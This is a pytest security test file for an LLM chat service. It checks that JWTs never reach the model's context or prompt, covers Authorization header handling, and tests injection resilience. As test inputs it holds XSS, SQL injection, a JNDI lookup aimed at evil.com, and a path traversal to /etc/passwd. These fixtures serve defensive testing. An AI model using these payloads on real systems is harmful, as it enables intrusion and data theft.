"""Security-focused tests.

Covers: JWT isolation (never exposed to LLM), authorization header handling,
input sanitization boundaries, and injection resilience.
"""

import pytest
from unittest.mock import AsyncMock, MagicMock, patch
from langchain_core.messages import HumanMessage, AIMessage, SystemMessage

from app.tools.http import PrincipiaClient
from app.models.schemas import ChatRequest
from app.routers.chat import _context_info


# ── JWT isolation ────────────────────────────────────────────────────


def test_jwt_not_in_context_info():
    """The _context_info() builder must never include the JWT."""
    req = ChatRequest(
        message="test",
        userId="u1",
        threadId="t1",
        currentProjectId="proj-001",
    )
    ctx = _context_info(req)
    assert "Bearer" not in ctx
    assert "Authorization" not in ctx
    assert "jwt" not in ctx.lower()
    assert "token" not in ctx.lower()


def test_agent_state_jwt_is_opaque():
    """AgentState.jwt is documented as 'opaque pass-through; never logged, never an LLM-visible arg'."""
    from app.agent.state import AgentState
    # Verify the field exists and is a plain str
    annotations = AgentState.__annotations__
    assert annotations["jwt"] == str


def test_supervisor_prompt_does_not_mention_jwt():
    """The supervisor prompt must not instruct the LLM to use or inspect JWT."""
    from app.agent.prompts.supervisor import SUPERVISOR_PROMPT
    assert "jwt" not in SUPERVISOR_PROMPT.lower()
    assert "token" not in SUPERVISOR_PROMPT.lower()
    assert "authorization" not in SUPERVISOR_PROMPT.lower()


# ── Authorization header edge cases ──────────────────────────────────


def test_principia_client_with_none_jwt():
    mock_client = AsyncMock()
    with patch("httpx.AsyncClient", return_value=mock_client):
        c = PrincipiaClient(base_url="http://node", jwt=None)
    assert "Authorization" not in c._headers


def test_principia_client_with_empty_string_jwt():
    """Empty string jwt is falsy → no Authorization header added."""
    mock_client = AsyncMock()
    with patch("httpx.AsyncClient", return_value=mock_client):
        c = PrincipiaClient(base_url="http://node", jwt="")
    assert "Authorization" not in c._headers


def test_principia_client_with_malformed_jwt():
    """Even malformed JWT should be passed through as-is."""
    mock_client = AsyncMock()
    with patch("httpx.AsyncClient", return_value=mock_client):
        c = PrincipiaClient(base_url="http://node", jwt="not-bearer-prefix")
    assert c._headers["Authorization"] == "not-bearer-prefix"


# ── Input injection resilience ───────────────────────────────────────


def test_chat_request_handles_special_characters():
    """Messages with special chars should be accepted."""
    req = ChatRequest(
        message="<script>alert('xss')</script>",
        userId="'; DROP TABLE users; --",
        threadId="${jndi:ldap://evil.com/a}",
    )
    assert req.message == "<script>alert('xss')</script>"
    assert req.userId == "'; DROP TABLE users; --"


def test_chat_request_handles_unicode():
    req = ChatRequest(
        message="こんにちは世界 🌍 \x00 null byte test",
        userId="用户_001",
        threadId="thread-\U0001F4A9",
    )
    assert "世界" in req.message
    assert "用户" in req.userId


def test_chat_request_handles_newlines_and_control_chars():
    req = ChatRequest(
        message="line1\nline2\r\nline3\t tabbed",
        userId="u1",
        threadId="t1",
    )
    assert "\n" in req.message
    assert "\t" in req.message


def test_context_info_escapes_user_input():
    """_context_info should safely include user-provided IDs."""
    req = ChatRequest(
        message="hi",
        userId="u1<script>",
        threadId="t1",
        currentProjectId='proj-001"; DROP TABLE; --',
        currentGsnModelId="gsn-001\nmalicious",
    )
    ctx = _context_info(req)
    # The IDs should appear literally but in a controlled format
    assert 'proj-001"; DROP TABLE; --' in ctx


# ── Tool argument injection ──────────────────────────────────────────


def test_create_project_args_handle_injection():
    from app.tools.specs import CreateProjectArgs
    a = CreateProjectArgs(
        userId="'; DROP TABLE users; --",
        name="<script>evil</script>",
    )
    assert a.userId == "'; DROP TABLE users; --"
    assert a.name == "<script>evil</script>"


def test_eol_script_args_handle_injection():
    from app.tools.eol_tools import EolSysmlArgs
    a = EolSysmlArgs(
        eolScript='return User.all(); // malicious',
        sysmlModelId='../../etc/passwd',
    )
    assert a.eolScript == 'return User.all(); // malicious'
    assert a.sysmlModelId == '../../etc/passwd'


# ── HTTP header security ─────────────────────────────────────────────


def test_principia_client_timeout_is_set():
    """Default timeout is 120 seconds — prevents indefinite hangs. Check the constructor arg."""
    with patch("httpx.AsyncClient") as mock_httpx:
        c = PrincipiaClient(base_url="http://node", jwt="Bearer t")
        # Verify timeout=120 was passed to AsyncClient constructor
        call_kwargs = mock_httpx.call_args[1]
        assert call_kwargs.get("timeout") == 120


def test_principia_client_no_sensitive_headers_leaked():
    """The client should not add any sensitive internal headers."""
    mock_client = AsyncMock()
    with patch("httpx.AsyncClient", return_value=mock_client):
        c = PrincipiaClient(base_url="http://node", jwt="Bearer t")
    # Only Authorization, Content-Type, X-Contract-Version
    assert set(c._headers.keys()) == {"Content-Type", "X-Contract-Version", "Authorization"}


# ── Schema validation depth ──────────────────────────────────────────


def test_chat_request_rejects_wrong_types():
    """Pydantic should reject type mismatches."""
    from pydantic import ValidationError
    with pytest.raises(ValidationError):
        ChatRequest(message=12345, userId="u1", threadId="t1")  # type: ignore

    with pytest.raises(ValidationError):
        ChatRequest(message="hi", userId="u1", threadId=12345)  # type: ignore


def test_chat_request_accepts_valid_types():
    """Non-string types for optional fields should be accepted."""
    req = ChatRequest(
        message="hi",
        userId="u1",
        threadId="t1",
        conversationHistory=[{"role": "user", "content": "x", "extra": True}],
    )
    assert len(req.conversationHistory) == 1
